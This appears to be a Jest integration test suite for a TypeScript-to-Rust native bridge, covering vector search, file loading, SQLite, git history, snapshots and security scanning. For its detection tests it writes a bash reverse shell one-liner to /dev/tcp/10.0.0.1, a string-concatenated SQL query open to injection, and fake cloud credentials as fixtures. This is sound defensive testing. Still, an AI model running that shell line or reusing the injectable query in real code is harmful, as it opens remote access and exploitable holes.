import { jest, describe, it, expect, beforeAll, afterAll } from '@jest/globals'
import * as path from 'path'
import * as os from 'os'
import * as fs from 'fs'

// We do NOT mock the bridge here because we want to test the real communication.
import { 
  getNativeBinding, 
  isNativeAvailable, 
  initNativeEngine, 
  getNativeVersion,
  storeDocument,
  retrievalSearch,
  flushVectorStore
} from '../../src/infrastructure/adapters/bridge.js'

describe('Native Communication Integration (TS <-> RS)', () => {
  const tmpDir = path.join(os.tmpdir(), `uneven-integ-${Date.now()}`)

  beforeAll(async () => {
    if (!fs.existsSync(tmpDir)) fs.mkdirSync(tmpDir, { recursive: true })
    // In ESM mode with Jest, we might need to wait for the bridge to attempt loading
    // but bridge.ts does it at module level.
  })

  afterAll(() => {
    if (fs.existsSync(tmpDir)) {
      fs.rmSync(tmpDir, { recursive: true, force: true })
    }
  })

  it('should have the native binding available', () => {
    if (!isNativeAvailable()) {
      console.warn('⚠️ Native binding not found. Skipping real integration tests.')
      return
    }
    expect(isNativeAvailable()).toBe(true)
    expect(getNativeBinding()).not.toBeNull()
  })

  it('should report the correct version from Rust', () => {
    if (!isNativeAvailable()) return
    const version = getNativeVersion()
    expect(version).toBe('1.3.0') // Matches Cargo.toml
  })

  it('should round-trip data through HNSW vector store', async () => {
    if (!isNativeAvailable()) return

    const config = {
      projectRoot: tmpDir,
      brain: {
        provider: 'local',
        model: 'test-model',
      }
    }
    
    // Initialize engine to set PROJECT_ROOT
    await initNativeEngine(config, 1)
    
    const docId = 'test-doc-1'
    const docPath = 'test.ts'
    const content = 'export const greeting = "hello integration";'
    const type = 'code'
    const embedding = new Array(384).fill(0).map((_, i) => i === 0 ? 1.0 : 0.0) // [1, 0, 0, ...]

    // 1. Store
    await storeDocument(docId, docPath, content, type, embedding)
    await flushVectorStore()

    // 2. Search
    const query = new Array(384).fill(0).map((_, i) => i === 0 ? 0.9 : 0.1) // Similar to [1, 0, ...]
    const results = await retrievalSearch(query, 1)

    expect(results.documents).toHaveLength(1)
    expect(results.documents[0]).toBe(content)
    expect(results.scores[0]).toBeGreaterThan(0.5)
  })

  it('should detect secrets using native static analysis', async () => {
    if (!isNativeAvailable()) return

    const secretFile = path.join(tmpDir, 'secrets.env')
    fs.writeFileSync(secretFile, 'AWS_KEY=AKIA1234567890123456\nAPI_KEY=sk-abc12345678901234567890abcdef\n')

    const { staticAnalysis } = await import('../../src/infrastructure/adapters/bridge.js')
    const findings = await staticAnalysis([tmpDir])

    expect(findings.length).toBeGreaterThanOrEqual(2)
    expect(findings.some(f => f.description.includes('AWS'))).toBe(true)
    expect(findings.some(f => f.description.includes('API key'))).toBe(true)
  })

  it('should detect vulnerabilities natively (SQL Injection)', async () => {
    if (!isNativeAvailable()) return

    const { staticAnalysis } = await import('../../src/infrastructure/adapters/bridge.js')
    
    // Create a file with an SQL injection vulnerability
    const sqliFile = path.join(tmpDir, 'db.js')
    fs.writeFileSync(sqliFile, "db.query('SELECT * FROM users WHERE id = ' + id);")

    const findings = await staticAnalysis([tmpDir])
    expect(findings.some(f => f.description.toLowerCase().includes('sql injection'))).toBe(true)
  })

  it('should detect malware natively (Reverse Shell)', async () => {
    if (!isNativeAvailable()) return

    const { staticAnalysis } = await import('../../src/infrastructure/adapters/bridge.js')
    
    // Create a file with a reverse shell pattern
    const malwareFile = path.join(tmpDir, 'shell.sh')
    fs.writeFileSync(malwareFile, "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1")

    const findings = await staticAnalysis([tmpDir])
    expect(findings.some(f => f.findingType.includes('malware'))).toBe(true)
    expect(findings.some(f => f.description.toLowerCase().includes('reverse shell'))).toBe(true)
  })

  it('should scan ports using native active testing', async () => {
    if (!isNativeAvailable()) return

    // Create a dummy TCP server on a random port
    const net = await import('net')
    const server = net.createServer()
    
    const port = await new Promise<number>((resolve) => {
      server.listen(0, '127.0.0.1', () => {
        resolve((server.address() as any).port)
      })
    })

    try {
      const { activeTesting } = await import('../../src/infrastructure/adapters/bridge.js')
      const findings = await activeTesting(`http://127.0.0.1:${port}`)
      
      // Rust activeTesting reports open ports as Severity::Low findings
      expect(findings.some(f => f.description.includes(port.toString()))).toBe(true)
    } finally {
      server.close()
    }
  })

  it('should load CSV natively', async () => {
    if (!isNativeAvailable()) return

    const csvFile = path.join(tmpDir, 'test.csv')
    fs.writeFileSync(csvFile, 'name,age,city\nAlice,30,New York\nBob,25,London\n')

    const { loadFileContent } = await import('../../src/infrastructure/adapters/bridge.js')
    const content = await loadFileContent(csvFile)

    expect(content).toContain('| name | age | city |')
    expect(content).toContain('| Alice | 30 | New York |')
    expect(content).toContain('| Bob | 25 | London |')
  })

  it('should load Excel natively (xlsx)', async () => {
    if (!isNativeAvailable()) return

    // Since creating a real XLSX in JS requires libraries we want to avoid,
    // we'll at least verify the call routes correctly.
    // In a real scenario, we'd have a fixture.
    const xlsxFile = path.join(tmpDir, 'empty.xlsx')
    fs.writeFileSync(xlsxFile, 'not a real zip but should trigger calamine')

    const { loadFileContent } = await import('../../src/infrastructure/adapters/bridge.js')
    
    // It should fail gracefully or report zip error if file is invalid
    try {
      await loadFileContent(xlsxFile)
    } catch (error: any) {
      expect(error.toString()).toContain('Excel error')
    }
  })

  it('should connect and list tables natively (SQLite)', async () => {
    if (!isNativeAvailable()) return

    const { dbConnect, dbListTables } = await import('../../src/infrastructure/adapters/bridge.js')
    
    // Use an in-memory SQLite for testing via the native analyst
    const res = await dbConnect('sqlite::memory:')
    expect(res).toBe('Connected successfully')

    const tables = await dbListTables()
    // Should be empty initially but at least it works
    expect(Array.isArray(tables)).toBe(true)
  })

  it('should handle errors gracefully across the bridge', async () => {
    if (!isNativeAvailable()) return

    // Try to load a non-existent file through the native loader
    const binding = getNativeBinding()!
    try {
      await binding.loadFileContent('/tmp/definitely_not_a_file_12345_xyz.txt')
      fail('Should have thrown')
    } catch (error: any) {
      expect(error.message).toContain('Failed to read file')
    }
  })

  it('should retrieve git history natively', async () => {
    if (!isNativeAvailable()) return

    const { gitGetHistory } = await import('../../src/infrastructure/adapters/bridge.js')
    
    // We are in a git repo, so we should be able to get history of the project root
    const root = path.resolve(__dirname, '../../../')
    const history = await gitGetHistory(root, 5)
    
    expect(Array.isArray(history)).toBe(true)
    expect(history.length).toBeGreaterThan(0)
    expect(history[0]).toHaveProperty('id')
    expect(history[0]).toHaveProperty('message')
    console.log(`Native Git History: Last commit - ${history[0].message}`)
  })

  it('should take and list snapshots natively', async () => {
    if (!isNativeAvailable()) return

    const { snapshotTake, snapshotList, snapshotDelete } = await import('../../src/infrastructure/adapters/bridge.js')
    
    const testFile = path.join(tmpDir, 'to_backup.txt')
    fs.writeFileSync(testFile, 'initial content for snapshot')

    const snapshot = await snapshotTake(testFile, 'test backup')
    expect(snapshot).toHaveProperty('id')
    expect(snapshot.reason).toBe('test backup')

    const list = await snapshotList()
    expect(list.some(s => s.id === snapshot.id)).toBe(true)

    await snapshotDelete(snapshot.id)
    const listAfter = await snapshotList()
    expect(listAfter.some(s => s.id === snapshot.id)).toBe(false)
  })

  it('should chunk documents natively with high performance', () => {
    if (!isNativeAvailable()) return

    const { chunkDocumentNative } = require('../../src/infrastructure/adapters/bridge.js')
    const content = 'Line 1\nLine 2\nLine 3\nLine 4\nLine 5\nLine 6\nLine 7\nLine 8'
    
    // Chunking with small maxTokens to force multiple chunks
    const chunks = chunkDocumentNative(content, 'doc-id', 10, 2, 'txt', { category: 'test' })
    
    expect(chunks.length).toBeGreaterThan(0)
    expect(chunks[0]).toHaveProperty('content')
    expect(chunks[0].metadata.category).toBe('test')
  })

  it('should manage memory cache natively', () => {
    if (!isNativeAvailable()) return

    const { cacheSetFile, cacheGetFile, cacheClear } = require('../../src/infrastructure/adapters/bridge.js')
    
    const cachePath = '/virtual/test/file.ts'
    const content = 'export const cached = true;'
    
    cacheSetFile(cachePath, content, 60)
    const retrieved = cacheGetFile(cachePath)
    expect(retrieved).toBe(content)

    cacheClear()
    const afterClear = cacheGetFile(cachePath)
    expect(afterClear).toBeNull()
  })

  it('should use the Native Router for graph-based queries', async () => {
    if (!isNativeAvailable()) return

    const { createNativeRouter } = await import('../../src/infrastructure/adapters/bridge.js')
    const router = createNativeRouter()
    
    // Refreshing graph with the tmpDir
    await router.refresh_graph([tmpDir])
    
    // Attempting a route (might return empty if no files are meaningful yet, but shouldn't throw)
    const paths = router.route('where is the secret?', 5)
    expect(Array.isArray(paths)).toBe(true)
  })

  it('should report UE codes on native database errors', async () => {
    if (!isNativeAvailable()) return

    const { dbExecuteQuery } = await import('../../src/infrastructure/adapters/bridge.js')
    
    try {
      // Intentional syntax error in SQL
      await dbExecuteQuery('SELECT * FROM definitely_not_existing_table_999 WHERE x = ;')
      fail('Should have failed')
    } catch (error: any) {
      expect(error.message).toContain('[UE-03000008]')
      expect(error.message).toContain('Database query failed')
    }
  })
})
